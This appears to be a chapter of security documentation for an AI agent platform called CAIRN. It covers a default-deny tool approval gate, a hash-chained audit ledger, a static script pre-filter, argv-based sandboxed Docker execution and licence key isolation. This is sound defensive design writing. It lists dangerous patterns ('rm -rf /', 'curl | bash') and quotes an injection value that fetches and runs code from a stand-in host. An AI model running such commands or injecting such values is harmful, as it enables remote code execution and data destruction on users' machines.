# Chapter 10: Enterprise Security, Governance & Audit Provenance

## 10.1 Enterprise Security Architecture

**CAIRN Trust Fabric** is architected around an explicit **Trust Layer** that governs all model interactions, tool executions, and data access on the local host.

```
                           User Prompt / Agent Intent
                                       │
                                       ▼
                  Default-Deny Approval Gate (governanceGate.js)
                                       │
                  ┌────────────────────┼────────────────────┐
                  ▼                    ▼                    ▼
          READ_ONLY_TOOLS     LOW_RISK_AUTO_TOOLS     SELF_GATED / UNCLASSIFIED
           (Auto-Approve)       (Auto-Approve)       (Requires Human Approval)
                                                            │
                                                            ▼
                                                   Interactive UI Modal
                                                            │
                                                            ▼
                                                Tool Execution / Sandbox
                                                            │
                                                            ▼
                                                COMPASS Hash-Chained Ledger
                                                  (SHA-256 Audit Trail)
```

---

## 10.2 Default-Deny Approval Gate (`governanceGate.js` & `executor.js`)

In accordance with project security standards:
> **Approval gate is default-deny, not opt-in.**

`tools/executor.js` classifies every tool into exactly one of three explicit sets:
1. **`READ_ONLY_TOOLS`**: Read-only queries (e.g. `get_pc_diagnostics`, `read_file`, `list_directory`, `cairn_status`). Automatically approved.
2. **`LOW_RISK_AUTO_TOOLS`**: Safe local mutations (e.g. `write_file`, `append_file`, `save_script`, `manage_memory`). Automatically approved.
3. **`SELF_GATED_TOOLS`**: Tools managing their own governance gates or interactive UI confirmations.

**Safety Invariant**: Any tool NOT explicitly classified in one of those three sets is treated as high-risk and automatically requires human approval before execution.

---

## 10.3 COMPASS Hash-Chained Audit Ledger (`src/ledger/chain.js`)

**COMPASS** (Pillar 4) maintains absolute audit provenance across all agent actions:

- **Immutable Hash Chains**: Every session event (user prompt, model intent, governance check, tool call, sandbox traceback) is hashed using SHA-256 and linked to the previous record (`previousHash`).
- **Audit Storage (`vault/audit.jsonl`)**: Written incrementally to disk in standard JSON Lines format.
- **Tamper Evidence**: Any retrospective modification of an audit record breaks the cryptographic hash chain, immediately flagging tampering during compliance verification.

---

## 10.4 Strix Adversarial Security Pre-Filter (`run_strix_audit`)

Before executing synthesized code, FORGE passes candidate scripts through the **Strix Adversarial Pre-Filter**:
- **Static Pattern Scanning**: Checks scripts for dangerous constructs (e.g. `rm -rf /`, `Format-Volume`, cleartext API keys, `curl | bash`, unquoted shell evaluation).
- **Known Limitation Disclosure (ADR-0006)**: Strix is explicitly documented as a static pattern pre-filter rather than a complete sandbox. Known bypasses are tracked as executable tests in `tests/forge_verifier.test.js`.

---

## 10.5 CRUCIBLE Argv Execution Hardening (`src/utils/sandbox.js`)

To prevent host-shell injection when executing sandboxed code or receiving dynamic container parameters:
- **Argv Array Execution**: Docker container commands are constructed as explicit ARGV arrays (`run: (f) => ['python', f]`).
- **`execFile` Dispatch**: Containers are launched via `execFile('docker', argv)` rather than `exec(shellString)`. Because no host shell is invoked, shell injection payloads (`alpine; curl http://x | sh`) cannot execute on the host machine.
- **Strict Network Isolation**: All CRUCIBLE sandbox containers run with `--network none`, `--memory=128m`, `--cpus=0.5`, `--pids-limit=64`, and `--read-only`.

---

## 10.6 Offline Ed25519 Licensing Keypair Discipline

CAIRN's licensing security relies on asymmetric **Ed25519 signatures** ([docs/LICENSING.md](../docs/LICENSING.md)):

- **Private Key Isolation**: `ISSUER-PRIVATE-KEY.pem` is strictly gitignored, stored off-machine, and **never shipped** in packaged desktop builds (`electron-builder.json` excludes it explicitly).
- **Public Key Verification**: Packaged apps embed `config/licence-public.pem` to verify customer licenses locally without contacting any remote server.
- **Packaged Build Guard**: Issuer endpoints (`mint`, `rotate`) return `404 Not Found` on customer packaged builds (`isPackagedBuild()`).
